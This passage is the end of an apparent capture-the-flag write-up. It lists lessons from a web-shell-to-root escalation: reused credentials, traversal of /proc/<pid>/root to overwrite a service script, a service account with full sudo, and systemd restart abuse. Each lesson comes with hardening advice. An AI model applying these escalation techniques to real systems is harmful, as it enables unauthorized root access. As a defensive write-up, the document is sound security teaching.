   the password was reused for the system account. Credentials should not be
   compiled into client-accessible binaries, and service accounts should not
   share reusable passwords with management interfaces.
4. **Mount-namespace hardening is not a user boundary.** Apache's unit hid
   `/etc/sudoers` and made `/home` read-only, which blocked direct sudo. But the
   same `abidle` user could traverse `/proc/<worker_pid>/root` into the worker's
   unhardened mount namespace and overwrite an owned script. Isolation should
   use distinct users, hide same-UID processes where feasible, apply the same
   `ProtectHome`/`InaccessiblePaths` rules to the worker, and keep scripts
   executed by services root-owned and read-only.
5. **Do not give a service account full sudo.** The worker and web shell share
   the `abidle` account, and the real namespace grants `(ALL : ALL) ALL`.
   Compromising either execution context as `abidle` immediately yields root
   once code runs outside Apache's masked namespace. Service accounts should
   have no interactive sudo rights and should run with least privilege.
6. **Systemd restart policies amplify writable scripts.** `Restart=always` and
   a writable bash script turned a file overwrite into immediate code execution;
   the solver only had to kill the worker to trigger it. Unit `ExecStart`
   scripts should be root-owned and immutable to the service user.
7. **Validate both the escape and the cleanup.** The solver restored the
   original engine and worker, verified their SHA-256 hashes, removed the proof
   file, and confirmed a clean worker restart. Web shell and helper removal is
   attempted in the solver's `finally` block. Exit code `0` requires every
   selected route to produce flags and the engine/worker restorations to
   verify, which keeps a successful root run from leaving the target altered.

---

*Writeup by: vulnquest58 | Date: 18 December 2026*
